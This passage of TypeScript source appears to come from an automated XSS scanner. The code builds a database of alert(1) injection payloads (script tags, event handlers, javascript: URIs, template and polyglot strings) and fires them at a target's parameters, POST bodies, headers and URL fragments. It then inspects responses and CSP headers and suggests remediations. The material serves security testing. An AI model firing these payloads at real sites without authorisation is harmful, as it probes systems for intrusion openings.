        id: `GEN-POL-${String(idCounter++).padStart(4, '0')}`,
        payload: pg,
        category: 'polyglot',
        context: ['html', 'attribute-value', 'script-block'],
        browser: ['all'],
        description: `Polyglot: ${pg.substring(0, 40)}`,
        severity: 'critical',
        bypassTechnique: 'polyglot-variation',
        requiresInteraction: false,
        cspBypass: false,
        obfuscationLevel: 0
      });
    }
  }

  // Generate DOM-based patterns
  const domPatterns = [
    { p: '<img src=1 onerror=alert(1)>', ctx: ['inner-html'] },
    { p: '<svg/onload=alert(1)>', ctx: ['inner-html'] },
    { p: 'javascript:alert(1)', ctx: ['location'] },
    { p: '\'-alert(1)-\'', ctx: ['eval'] },
    { p: '\\"-alert(1)//', ctx: ['json'] },
    { p: '</script><script>alert(1)</script>', ctx: ['dom-write'] },
    { p: '{{constructor.constructor("alert(1)")()}}', ctx: ['angular'] },
    { p: '${alert(1)}', ctx: ['template'] },
    { p: '#<img src=x onerror=alert(1)>', ctx: ['fragment'] },
    { p: '<a href="javascript:alert(1)">click</a>', ctx: ['inner-html'] },
  ];

  for (const dp of domPatterns) {
    if (additional.length < 1010) {
      additional.push({
        id: `GEN-DOM-${String(idCounter++).padStart(4, '0')}`,
        payload: dp.p,
        category: 'dom-based',
        context: dp.ctx,
        browser: ['all'],
        description: `DOM pattern: ${dp.p.substring(0, 35)}`,
        severity: 'high',
        bypassTechnique: 'dom-pattern',
        requiresInteraction: dp.p.includes('javascript:') || dp.p.includes('onclick'),
        cspBypass: dp.p.includes('javascript:'),
        obfuscationLevel: 0
      });
    }
  }

  // Fill remaining with random useful variations
  while (additional.length < 1050) {
    const randType = Math.floor(Math.random() * 5);
    let payload = '';
    
    switch(randType) {
      case 0:
        payload = `<img src=${Math.random().toString(36).substring(7)} onerror=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 1:
        payload = `<svg/onload=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 2:
        payload = `<script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 3:
        payload = `'"><script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 4:
        payload = `javascript:alert(${Math.floor(Math.random() * 100)})`;
        break;
    }
    
    additional.push({
      id: `GEN-RND-${String(idCounter++).padStart(4, '0')}`,
      payload,
      category: 'generated',
      context: ['html'],
      browser: ['all'],
      description: 'Generated random variation',
      severity: 'high',
      bypassTechnique: 'random-variation',
      requiresInteraction: payload.includes('javascript:') || payload.includes('onclick'),
      cspBypass: payload.includes('javascript:'),
      obfuscationLevel: 0
    });
  }

  return additional;
}

// Complete payload database
const COMPLETE_PAYLOADS: XssPayload[] = [...BASE_PAYLOADS, ...generateAdditionalPayloads()];

// ============================================================================
// Utility Functions
// ============================================================================

/**
 * Generate unique marker for this scan session
 */
function generateMarker(): string {
  return `${MARKER_PREFIX}${Date.now().toString(36)}_${Math.random().toString(36).substring(2, 10)}${MARKER_SUFFIX}`;
}

/**
 * Escape HTML special characters
 */
function escapeHtml(str: string): string {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
}

/**
 * Generate unique vulnerability ID
 */
function generateVulnId(): string {
  return `XSS-${Date.now()}-${Math.random().toString(36).substring(2, 11)}`;
}

/**
 * Get surrounding context from response body around position
 */
function getSurroundingContext(body: string, position: number, contextLength: number = 100): string {
  const start = Math.max(0, position - contextLength);
  const end = Math.min(body.length, position + contextLength);
  return body.substring(start, end);
}

/**
 * Detect if string is HTML entity encoded
 */
function detectHtmlEntityEncoding(str: string): { isEncoded: boolean; methods: string[] } {
  const methods: string[] = [];
  
  // Check for decimal entities: &#123;
  if (/&#[0-9]+;/.test(str)) methods.push('decimal-entity');
  
  // Check for hex entities: &#x7B;
  if (/&#[xX][0-9a-fA-F]+;/.test(str)) methods.push('hex-entity');
  
  // Check for named entities: &lt;, &gt;, &amp;, &quot;
  if (/&(lt|gt|amp|quot|apos|nbsp);/i.test(str)) methods.push('named-entity');
  
  return {
    isEncoded: methods.length > 0,
    methods
  };
}

/**
 * Check if payload appears unescaped in response
 */
function checkReflectedXSS(payload: string, responseHtml: string): {
  isReflected: boolean;
  isUnescaped: boolean;
  position: number;
  context: string;
} {
  // First check if any part of payload is present
  const cleanPayload = payload.replace(/[<>"']/g, '');
  
  if (!responseHtml.includes(cleanPayload) && cleanPayload.length > 3) {
    return { isReflected: false, isUnescaped: false, position: -1, context: '' };
  }
  
  // Check for exact or near-exact reflection
  let position = responseHtml.indexOf(payload);
  if (position !== -1) {
    const context = getSurroundingContext(responseHtml, position);
    return {
      isReflected: true,
      isUnescaped: true,
      position,
      context
    };
  }
  
  // Check for partial reflection (without markers)
  const partialPositions: number[] = [];
  let searchPos = 0;
  while (searchPos !== -1) {
    searchPos = responseHtml.indexOf(cleanPayload, searchPos);
    if (searchPos !== -1) {
      partialPositions.push(searchPos);
      searchPos++;
    }
  }
  
  if (partialPositions.length > 0) {
    // Check if the reflection is within an HTML context that could be exploitable
    for (const pos of partialPositions) {
      const context = getSurroundingContext(responseHtml, pos, 50);
      
      // Check if it's inside a dangerous context
      const dangerousContexts = [
        /[<>]/,  // Near HTML tags
        /=\s*["']/,  // Inside attribute values
        /on\w+\s*=/,  // Near event handlers
        /<script/i,  // In script block
        /javascript:/i,  // In JS URI
      ];
      
      for (const dc of dangerousContexts) {
        if (dc.test(context)) {
          return {
            isReflected: true,
            isUnescaped: !detectHtmlEntityEncoding(context).isEncoded,
            position: pos,
            context
          };
        }
      }
    }
    
    return {
      isReflected: true,
      isUnescaped: false,
      position: partialPositions[0],
      context: getSurroundingContext(responseHtml, partialPositions[0])
    };
  }
  
  return { isReflected: false, isUnescaped: false, position: -1, context: '' };
}

/**
 * Determine injection context from where payload appears in response
 */
function determineInjectionContext(responseHtml: string, position: number): InjectionContext {
  const precedingText = responseHtml.substring(Math.max(0, position - 200), position);
  
  // Check for attribute context
  if (/\w+=\s*["'][^"']*$/.test(precedingText)) {
    return 'html-attribute';
  }
  
  // Check for script block context
  if (/<script[\s>][^]*$/i.test(precedingText)) {
    return 'javascript';
  }
  
  // Check for style context
  if (/<style[\s>][^]*$/i.test(precedingText)) {
    return 'css';
  }
  
  // Check for href/src context
  if (/(href|src|action|formaction)\s*=\s*["'][^"']*$/i.test(precedingText)) {
    return 'href-src';
  }
  
  // Default to HTML body
  return 'html-body';
}

/**
 * Analyze security headers from response
 */
function analyzeSecurityHeaders(headers: Record<string, string>): SecurityHeaderAnalysis {
  const csp = headers['content-security-policy'] || headers['CSP'] || '';
  const xFrameOptions = headers['x-frame-options'] || '';
  const xContentTypeOptions = headers['x-content-type-options'] || '';
  const xXssProtection = headers['x-xss-protection'] || '';
  
  const cspPresent = !!csp;
  const cspEffective = cspPresent && (
    csp.includes("default-src 'none'") ||
    csp.includes("default-src 'self'") ||
    (csp.includes("script-src") && !csp.includes("'unsafe-inline'") && !csp.includes("'unsafe-eval'"))
  );
  
  // Determine CSP bypass vectors based on policy
  const cspBypassVectors: string[] = [];
  if (csp) {
    if (csp.includes("'unsafe-inline'")) cspBypassVectors.push('inline-scripts-allowed');
    if (csp.includes("'unsafe-eval'")) cspBypassVectors.push('eval-allowed');
    if (csp.includes('data:')) cspBypassVectors.push('data-uris-allowed');
    if (/\*/.test(csp)) cspBypassVectors.push('wildcard-source');
    if (csp.includes('cdnjs.cloudflare.com') || csp.includes('cdn.jsdelivr.net')) {
      cspBypassVectors.push('trusted-cdn-jsonp');
    }
  } else {
    cspBypassVectors.push('no-csp');
  }
  
  return {
    cspPresent,
    cspPolicy: csp || undefined,
    xFrameOptions: xFrameOptions || undefined,
    xContentTypeOptions: xContentTypeOptions === 'nosniff',
    xXssProtection: xXssProtection || undefined,
    contentTypeNosniff: xContentTypeOptions === 'nosniff',
    cspEffective,
    cspBypassVectors
  };
}

/**
 * Determine if vulnerability would be exploitable in modern browsers
 */
function assessBrowserExploitability(
  vulnType: string,
  payload: string,
  securityHeaders: SecurityHeaderAnalysis,
  injectionContext: InjectionContext
): boolean {
  // CSP blocks inline scripts
  if (securityHeaders.cspEffective && (payload.includes('<script') || payload.includes('onerror') || payload.includes('onload'))) {
    // Check if there are bypass vectors available
    if (securityHeaders.cspBypassVectors.length === 0 || 
        securityHeaders.cspBypassVectors.every(v => v === 'no-csp')) {
      return false;
    }
  }
  
  // Some payloads only work in old browsers
  const legacyOnly = [
    'expression(',  // CSS expression - IE only
    'vbscript:',     // VBScript - IE only
    '-moz-binding:', // Firefox only, old versions
  ];
  
  if (legacyOnly.some(p => payload.toLowerCase().includes(p))) {
    return false;
  }
  
  // Interaction-required payloads are still "exploitable" but need user interaction
  // We consider them exploitable since social engineering works
  
  // Data URIs blocked by CSP in most modern browsers
  if (payload.includes('data:text/html') && securityHeaders.cspEffective) {
    return false;
  }
  
  // JavaScript URIs mostly blocked in modern browsers except specific contexts
  if (payload.toLowerCase().includes('javascript:') && 
      !['href-src', 'url'].includes(injectionContext)) {
    return false;
  }
  
  return true;
}

/**
 * Get CWE identifier based on vulnerability type
 */
function getCWE(vulnType: string): 'CWE-79' | 'CWE-83' | 'CWE-87' {
  switch (vulnType) {
    case 'stored':
    case 'reflected':
      return 'CWE-79'; // Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
    case 'dom-based':
      return 'CWE-79'; // Also CWE-79 for DOM-based
    case 'mutation':
      return 'CWE-83'; // Improper Neutralization of Script in Attributes in a Web Page
    default:
      return 'CWE-79';
  }
}

/**
 * Get remediation advice based on vulnerability type and context
 */
function getRemediation(vulnType: string, parameter: string, injectionContext: InjectionContext): string {
  const baseRemediations: Record<string, string> = {
    'reflected': `The parameter "${parameter}" is vulnerable to reflected XSS. Apply proper output encoding before rendering user input in HTML responses. Use framework-specific encoding functions (e.g., htmlspecialchars in PHP, escape in Django/Jinja2). Implement Content Security Policy (CSP) as defense-in-depth.`,
    'stored': `The parameter "${parameter}" is vulnerable to stored XSS. Sanitize input before storing. Apply output encoding when displaying stored data. Use allowlists for acceptable content. Implement CSP to mitigate impact.`,
    'dom-based': `DOM-based XSS detected. Avoid using dangerous JavaScript sinks (innerHTML, document.write, eval) with user-controlled input. Use safe alternatives like textContent, createElement, or frameworks with auto-escaping (React, Vue).`,
    'mutation': `Mutation XSS (mXSS) detected. The application uses an HTML parser that behaves differently than browsers. Update parser libraries. Use server-side rendering with consistent escaping. Test across multiple browsers.`
  };
  
  const contextRemediations: Record<InjectionContext, string> = {
    'html-body': ' For HTML body context, use HTML entity encoding (&lt;, &gt;, &amp;, etc.).',
    'html-attribute': ' For HTML attribute context, use attribute-specific encoding and always quote attribute values.',
    'javascript': ' For JavaScript context, use JSON serialization or Unicode escaping (\\uXXXX). Ensure proper string delimiters.',
    'url': ' For URL context, validate against allowlist of protocols (https:, http:). URL-encode properly.',
    'css': ' For CSS context, strictly avoid user input in CSS. Use allowlists for colors/sizes.',
    'inner-html': ' When setting innerHTML, sanitize first using DOMPurify or similar.',
    'script-block': ' Never insert user input directly into script blocks.',
    'href-src': ' Validate URLs. Reject javascript: and data: protocols.',
    'json': ' Use JSON.stringify for serialization. Parse with strict mode.',
    'template': ' Use template engine auto-escaping. Disable raw output filters.'
  };
  
  return (baseRemediations[vulnType] || baseRemediations['reflected']) + 
         (contextRemediations[injectionContext] || '');
}

// ============================================================================
// Main XSS Scanner Class
// ============================================================================

class ProductionXSSScanner {
  private timeout: number;
  private marker: string;

  constructor(timeout: number = DEFAULT_TIMEOUT) {
    this.timeout = timeout;
    this.marker = generateMarker();
  }

  /**
   * Execute a comprehensive XSS scan
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    const vulnerabilities: RealXSSVulnerability[] = [];
    
    try {
      const url = new URL(request.target);
      const options = request.options || {};
      
      console.log(`[XSS Scanner] Starting scan: ${request.target}`);
      console.log(`[XSS Scanner] Options: ${JSON.stringify(options)}`);
      
      // First, analyze security headers with baseline request
      const baselineResponse = await this.sendRequest(url.toString(), request.method || 'GET', request.headers);
      const securityHeaders = analyzeSecurityHeaders(baselineResponse.headers);
      
      console.log(`[XSS Scanner] Security analysis: CSP=${securityHeaders.cspPresent}, Effective=${securityHeaders.cspEffective}`);
      
      // Extract parameters to test
      const paramsToTest = this.extractParameters(url, request.params);
      console.log(`[XSS Scanner] Parameters to test: ${paramsToTest.map(p => p.name).join(', ')}`);
      
      let testedPayloads = 0;
      const contextsTested: Set<string> = new Set();
      
      // Test each parameter with various payloads
      for (const param of paramsToTest) {
        console.log(`[XSS Scanner] Testing parameter: ${param.name}`);
        
        const relevantPayloads = this.selectRelevantPayloads(param.name, request.contexts, options.maxPayloadsPerParam);
        
        for (const payload of relevantPayloads) {
          testedPayloads++;
          
          try {
            const result = await this.testParameter(url, param, payload, request, securityHeaders);
            if (result) {
              vulnerabilities.push(result);
              contextsTested.add(result.evidence.injectionContext);
              
              console.log(`[XSS Scanner] FOUND: ${result.type} XSS in ${param.name} (${result.severity})`);
              
              // Stop testing critical findings for this parameter after confirmed vuln
              if (result.severity === 'critical' && result.confidence >= 0.9) {
                console.log(`[XSS Scanner] Critical finding confirmed, moving to next parameter`);
                break;
              }
            }
          } catch (error) {
            // Continue testing other payloads on error
            continue;
          }
        }
        
        // Test POST body if enabled
        if (options.testPostBody && request.method === 'POST') {
          const postResults = await this.testPostBody(url, param, relevantPayloads.slice(0, 20), request, securityHeaders);
          vulnerabilities.push(...postResults);
          postResults.forEach(r => contextsTested.add(r.evidence.injectionContext));
        }
      }
      
      // Test header-based XSS if enabled
      if (options.testHeaders !== false) {
        console.log(`[XSS Scanner] Testing header injection...`);
        const headerResults = await this.testHeaderInjection(url, request, securityHeaders);
        vulnerabilities.push(...headerResults);
        headerResults.forEach(r => contextsTested.add(r.evidence.injectionContext));
      }
      
      // Test fragment-based XSS if enabled
      if (options.testFragments) {
        console.log(`[XSS Scanner] Testing fragment injection...`);
        const fragmentResults = await this.testFragmentInjection(url, request, securityHeaders);
        vulnerabilities.push(...fragmentResults);
        fragmentResults.forEach(r => contextsTested.add(r.evidence.injectionContext));
      }
      
      // Analyze DOM-based XSS sinks in baseline response
      console.log(`[XSS Scanner] Analyzing DOM sinks...`);
      const domResults = this.analyzeDOMSinks(baselineResponse.body);
      vulnerabilities.push(...domResults);
      domResults.forEach(r => contextsTested.add(r.evidence.injectionContext));
      
      const duration = Date.now() - startTime;
      console.log(`[XSS Scanner] Scan complete: ${vulnerabilities.length} vulnerabilities found in ${duration}ms`);
      
      return {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: paramsToTest.length,
        testedPayloads,
        contextsTested: Array.from(contextsTested),
        securityHeaders
      };
    } catch (error) {
      console.error(`[XSS Scanner] Scan error:`, error);
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        contextsTested: [],
        securityHeaders: {
          cspPresent: false,
          contentTypeNosniff: false,
          cspEffective: false,
          cspBypassVectors: ['no-csp']
        },
        error: error instanceof Error ? error.message : 'Unknown error occurred during scan'
      };
    }
  }

  /**
   * Send HTTP request and return response
   */
  private async sendRequest(
    url: string,
    method: string = 'GET',
    customHeaders?: Record<string, string>,
    body?: string
  ): Promise<{ status: number; headers: Record<string, string>; body: string }> {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);
    
    try {
      const headers: Record<string, string> = {
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'identity',  // Don't compress for easier analysis
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Connection': 'close',
        ...customHeaders
      };
      
      const fetchOptions: RequestInit = {
        method,
        headers,
        signal: controller.signal,
        redirect: 'manual',  // Handle redirects manually to see all responses
      };
      
      if (body && (method === 'POST' || method === 'PUT' || method === 'PATCH')) {
        headers['Content-Type'] = 'application/x-www-form-urlencoded';
        fetchOptions.body = body;
      }
      
      const response = await fetch(url, fetchOptions);
      
      // Read response body (limit size)
      const contentType = response.headers.get('content-type') || '';
      let bodyText = '';
      
      if (contentType.includes('text/') || contentType.includes('html') || contentType.includes('xml') || contentType.includes('json')) {
        const clonedResponse = response.clone();
        bodyText = await clonedResponse.text();
        
        // Truncate if too large
        if (bodyText.length > MAX_RESPONSE_SIZE) {
          bodyText = bodyText.substring(0, MAX_RESPONSE_SIZE) + '\n... [TRUNCATED]';
        }
      }
      
      clearTimeout(timeoutId);
      
      // Convert Headers object to plain record
      const responseHeaders: Record<string, string> = {};
      response.headers.forEach((value, key) => {
        responseHeaders[key] = value;
      });
      
      return { 
        status: response.status, 
        headers: responseHeaders, 
        body: bodyText 
      };
    } catch (error) {
      clearTimeout(timeoutId);
      throw error;
    }
  }

  /**
   * Extract testable parameters from URL
   */
  private extractParameters(
    url: URL,
    customParams?: Record<string, string>
  ): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        if (!params.find(p => p.name === name)) {
          params.push({ name, value: String(value) });
        }
      });
    }
    
    return params;
  }

  /**
   * Select relevant payloads based on context and configuration
   */
  private selectRelevantPayloads(
    paramName: string,
    contexts?: string[],
    maxPayloads?: number
  ): XssPayload[] {
    let payloads = COMPLETE_PAYLOADS;
    
    // Filter by context if specified
    if (contexts && contexts.length > 0) {
      payloads = payloads.filter(p =>
        p.context.some(c => contexts.some(rc => c.includes(rc) || rc.includes(c)))
      );
    }
    
    // Prioritize by severity and exploitability
    payloads.sort((a, b) => {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3 };
      const aScore = (severityOrder[a.severity] || 4) + (a.requiresInteraction ? 1 : 0) + (a.obfuscationLevel * 0.1);
      const bScore = (severityOrder[b.severity] || 4) + (b.requiresInteraction ? 1 : 0) + (b.obfuscationLevel * 0.1);
      return aScore - bScore;
    });
    
    // Return limited set for reasonable scan time
    const limit = maxPayloads || 50;
    return payloads.slice(0, limit);
  }

  /**
   * Test a single parameter with a payload
   */
  private async testParameter(
    url: URL,
    param: { name: string; value: string },
    payload: XssPayload,
    request: ScanRequest,
    securityHeaders: SecurityHeaderAnalysis
  ): Promise<RealXSSVulnerability | null> {
    // Create test URL with injected payload
    const testUrl = new URL(url.toString());
    const injectedValue = this.marker + payload.payload + this.marker;
    testUrl.searchParams.set(param.name, injectedValue);
    
    // Send test request
    const response = await this.sendRequest(testUrl.toString(), request.method || 'GET', request.headers);
    
    // Check for reflection
    const reflectionCheck = checkReflectedXSS(this.marker + payload.payload + this.marker, response.body);
    
    if (!reflectionCheck.isReflected) {
      return null;
    }
    
    // Determine injection context
    const injectionContext = determineInjectionContext(response.body, reflectionCheck.position);
    
    // Check for dangerous patterns in response
    const dangerousPatternMatch = this.checkDangerousPatterns(response.body, this.marker);
    
    // Calculate confidence based on multiple factors
    let confidence = 0.3; // Base confidence for reflection
    
    if (reflectionCheck.isUnescaped) {
      confidence += 0.3;
    }
    
    if (dangerousPatternMatch.found) {
      confidence += 0.3;
      confidence = Math.min(confidence, dangerousPatternMatch.confidence);
    }
    
    // Higher confidence for certain payload types
    if (['script-tag', 'event-handler', 'svg-based'].includes(payload.category)) {
      confidence += 0.1;
    }
    
    // Assess browser exploitability
    const browserExploitable = assessBrowserExploitability(
      'reflected',
      payload.payload,
      securityHeaders,
      injectionContext
    );
    
    // Determine severity
    let severity: 'critical' | 'high' | 'medium' | 'low' = payload.severity;
    if (!browserExploitable && (severity === 'critical' || severity === 'high')) {
      severity = severity === 'critical' ? 'high' : 'medium';
    }
    
    // Only report if confidence meets threshold
    if (confidence < 0.4) {
      return null;
    }
    
    // Detect encoding applied to our payload
    const encodingDetection = detectEncodingInResponse(response.body, this.marker);
    
    return {
      id: generateVulnId(),
      type: 'reflected',
      parameter: param.name,
      payload: payload.payload,
      url: testUrl.toString(),
      method: request.method || 'GET',
      evidence: {
        requestUrl: testUrl.toString(),
        responseSnippet: reflectionCheck.context,
        injectionContext,
        executed: dangerousPatternMatch.found && reflectionCheck.isUnescaped,
        reflectionPosition: {
          line: response.body.substring(0, reflectionCheck.position).split('\n').length,
          column: reflectionCheck.position - response.body.lastIndexOf('\n', reflectionCheck.position) - 1,
          context: reflectionCheck.context
        }
      },
      confidence: Math.min(confidence, 1),
      severity,
      browserExploitable,
      remediation: getRemediation('reflected', param.name, injectionContext),
      cwe: getCWE('reflected'),
      cspBypassRequired: securityHeaders.cspEffective && !browserExploitable,
      encodingDetected: encodingDetection.methods
    };
  }

  /**
   * Test POST body injection
   */
  private async testPostBody(
    url: URL,
    param: { name: string; value: string },
    payloads: XssPayload[],
    request: ScanRequest,
    securityHeaders: SecurityHeaderAnalysis
  ): Promise<RealXSSVulnerability[]> {
    const vulns: RealXSSVulnerability[] = [];
    
    for (const payload of payloads.slice(0, 10)) {
      try {
        const formData = new URLSearchParams();
        formData.set(param.name, this.marker + payload.payload + this.marker);
        
        // Preserve other parameters
        url.searchParams.forEach((value, name) => {
          if (name !== param.name) {
            formData.set(name, value);
          }
        });
        
        const response = await this.sendRequest(
          url.toString(), 
          'POST', 
          request.headers,
          formData.toString()
        );
        
        const reflectionCheck = checkReflectedXSS(this.marker + payload.payload + this.marker, response.body);
        
        if (reflectionCheck.isReflected) {
          const injectionContext = determineInjectionContext(response.body, reflectionCheck.position);
          const dangerousPatternMatch = this.checkDangerousPatterns(response.body, this.marker);
          const encodingDetection = detectEncodingInResponse(response.body, this.marker);
          
          vulns.push({
            id: generateVulnId(),
            type: 'stored', // POST often leads to stored XSS
            parameter: param.name,
            payload: payload.payload,
            url: url.toString(),
            method: 'POST',
            evidence: {
              requestUrl: url.toString(),
              responseSnippet: reflectionCheck.context,
              injectionContext,
              executed: dangerousPatternMatch.found && reflectionCheck.isUnescaped
            },
            confidence: reflectionCheck.isUnescaped ? 0.85 : 0.6,
            severity: payload.severity,
            browserExploitable: assessBrowserExploitability('stored', payload.payload, securityHeaders, injectionContext),
            remediation: getRemediation('stored', param.name, injectionContext),
            cwe: getCWE('stored'),
            encodingDetected: encodingDetection.methods
          });
        }
      } catch (e) {
        continue;
      }
    }
    
    return vulns;
  }

  /**
   * Test XSS via HTTP headers
   */
  private async testHeaderInjection(
    url: URL,
    request: ScanRequest,
    securityHeaders: SecurityHeaderAnalysis
  ): Promise<RealXSSVulnerability[]> {
    const vulns: RealXSSVulnerability[] = [];
    const headerPayloads = COMPLETE_PAYLOADS.filter(p => 
      ['script-tag', 'event-handler', 'svg-based'].includes(p.category)
    ).slice(0, 5);
    
    const headersToTest = [
      { name: 'User-Agent', prefix: '', suffix: '' },
      { name: 'Referer', prefix: '', suffix: '' },
      { name: 'X-Forwarded-Host', prefix: '', suffix: '' },
      { name: 'Cookie', prefix: 'session=', suffix: '; path=/' },
      { name: 'Origin', prefix: 'http://', suffix: '' },
    ];
    
    for (const headerConfig of headersToTest) {
      for (const payload of headerPayloads.slice(0, 3)) {
        try {
          const customHeaders: Record<string, string> = {
            ...request.headers,
            [headerConfig.name]: headerConfig.prefix + payload.payload + headerConfig.suffix
          };
          
          const response = await this.sendRequest(url.toString(), 'GET', customHeaders);
          
          // Check if payload was reflected
          if (response.body.includes(payload.payload)) {
            const reflectionCheck = checkReflectedXSS(payload.payload, response.body);
            
            if (reflectionCheck.isReflected) {
              const injectionContext = determineInjectionContext(response.body, reflectionCheck.position);
              
              vulns.push({
                id: generateVulnId(),
                type: 'reflected',
                parameter: `header:${headerConfig.name}`,
                payload: payload.payload,
                url: url.toString(),
                method: 'GET',
                evidence: {
                  requestUrl: url.toString(),
                  responseSnippet: reflectionCheck.context,
                  injectionContext,
                  executed: reflectionCheck.isUnescaped
                },
                confidence: reflectionCheck.isUnescaped ? 0.7 : 0.5,
                severity: 'high',
                browserExploitable: assessBrowserExploitability('reflected', payload.payload, securityHeaders, injectionContext),
                remediation: `Encode the ${headerConfig.name} header value before using in HTML output. Use a strict allowlist for header values.`,
                cwe: getCWE('reflected')
              });
            }
          }
        } catch (e) {
          continue;
        }
      }
    }
    
    return vulns;
  }

  /**
   * Test XSS via URL fragments
   */
  private async testFragmentInjection(
    url: URL,
    request: ScanRequest,
    securityHeaders: SecurityHeaderAnalysis
  ): Promise<RealXSSVulnerability[]> {
    const vulns: RealXSSVulnerability[] = [];
    const fragmentPayloads = COMPLETE_PAYLOADS.filter(p =>
      ['dom-based', 'javascript-uri'].includes(p.category) || 
      p.context.includes('url')
    ).slice(0, 10);
    
    for (const payload of fragmentPayloads.slice(0, 5)) {
      try {
        const fragmentUrl = new URL(url.toString());
        fragmentUrl.hash = this.marker + payload.payload + this.marker;
        
        // Fragments aren't sent to server, so we're checking if the page
        // has client-side code that processes fragments unsafely
        const response = await this.sendRequest(fragmentUrl.toString(), 'GET', request.headers);
        
        // Look for DOM XSS indicators in the page source
        const domIndicators = [
          /location\.hash/gi,
          /window\.location\.hash/gi,
          /location\.hash/gi,
          /#\S*[<>]/g,
        ];
        
        for (const indicator of domIndicators) {
          if (indicator.test(response.body)) {
            vulns.push({
              id: generateVulnId(),
              type: 'dom-based',
              parameter: 'fragment',
              payload: payload.payload,
              url: fragmentUrl.toString(),
              method: 'GET',
              evidence: {
                requestUrl: fragmentUrl.toString(),
                responseSnippet: `Found DOM sink accessing location.hash: ${indicator.source}`,
                injectionContext: 'url',
                executed: false // Requires client-side verification
              },
              confidence: 0.55,
              severity: 'high',
              browserExploitable: true, // Client-side, so CSP may not help
              remediation: 'Avoid using location.hash directly in dangerous sinks. Sanitize fragment values before use. Use URLSearchParams for query-like data in hashes.',
              cwe: getCWE('dom-based')
            });
            break;
          }
        }
      } catch (e) {
        continue;
      }
    }
    
    return vulns;
  }

  /**
   * Check for dangerous XSS patterns in response
   */
  private checkDangerousPatterns(body: string, marker: string): { found: boolean; confidence: number; pattern?: string } {
    for (const { pattern, type, confidence } of DANGEROUS_PATTERNS) {
      // Reset regex state
      pattern.lastIndex = 0;
      
      const matches = body.match(pattern);
      if (matches) {
        // Verify the match contains our marker (from our injection)
        const markedMatch = matches.find(m => m.includes(marker));
        if (markedMatch) {
          return { 
            found: true, 
            confidence: confidence,
            pattern: type
          };
        }
      }
    }
    
    return { found: false, confidence: 0 };
  }

  /**
   * Analyze response for DOM-based XSS sinks
   */
  private analyzeDOMSinks(body: string): RealXSSVulnerability[] {
    const vulns: RealXSSVulnerability[] = [];
    const foundSinks = new Set<string>();
    
    for (const { pattern, type, severity, description } of DOM_SINKS) {
      // Reset regex state
      pattern.lastIndex = 0;
      
      let match;
      while ((match = pattern.exec(body)) !== null) {
        const sinkKey = `${type}-${match.index}`;
        if (foundSinks.has(sinkKey)) continue;
        foundSinks.add(sinkKey);
        
        const context = getSurroundingContext(body, match.index, 80);
        
        vulns.push({
          id: generateVulnId(),
          type: 'dom-based',
          parameter: `source:${type}`,
          payload: `[DOM SINK] ${type}: ${match[0]}`,
          url: '[Client-Side]',
          method: 'GET',
          evidence: {
            requestUrl: '[Analyzed from page source]',
            responseSnippet: context,
            injectionContext: 'javascript',
            executed: false // Cannot confirm without browser
          },
          confidence: severity === 'critical' ? 0.7 : 0.5,
          severity,
          browserExploitable: true, // DOM XSS typically bypasses CSP
          remediation: description + ' Replace with safe alternatives (textContent, createElement, etc.)',
          cwe: getCWE('dom-based')
        });
      }
    }
    
    return vulns;
  }

  /**
   * Calculate vulnerability summary statistics
   */
  private calculateSummary(vulnerabilities: RealXSSVulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length
    };
  }

  /**
   * Get payload database statistics
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number>; byContext: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    const byContext: Record<string, number> = {};
    
    for (const payload of COMPLETE_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      for (const ctx of payload.context) {
        byContext[ctx] = (byContext[ctx] || 0) + 1;
      }
    }
    
    return { total: COMPLETE_PAYLOADS.length, byCategory, byContext };
  }

  /**
   * List all available injection contexts
   */
  getContexts(): string[] {
    const contexts = new Set(COMPLETE_PAYLOADS.flatMap(p => p.context));
    return Array.from(contexts);
  }
}

/**
 * Detect what encoding (if any) was applied to our injected payload in the response
 */
function detectEncodingInResponse(body: string, marker: string): { isEncoded: boolean; methods: string[] } {
  const methods: string[] = [];
  
  // Find our marker in the response
  const markerIndex = body.indexOf(marker);
  if (markerIndex === -1) {
    return { isEncoded: false, methods: [] };
  }
  
  // Get text around marker
  const surroundingText = body.substring(markerIndex, markerIndex + 200);
  
  // Check for HTML entity encoding of angle brackets
  if (/&lt;/gi.test(surroundingText) || /&gt;/gi.test(surroundingText)) {
    methods.push('html-entity');
  }
  
  // Check for URL encoding
  if (/%3[Cc]|%3[Ee]|%20|%22|%27/gi.test(surroundingText)) {
    methods.push('url-encoding');
  }
  
  // Check for Unicode escapes
  if (/\\u[0-9a-fA-F]{4}/.test(surroundingText)) {
    methods.push('unicode-escape');
  }
  
  // Check for hex escapes
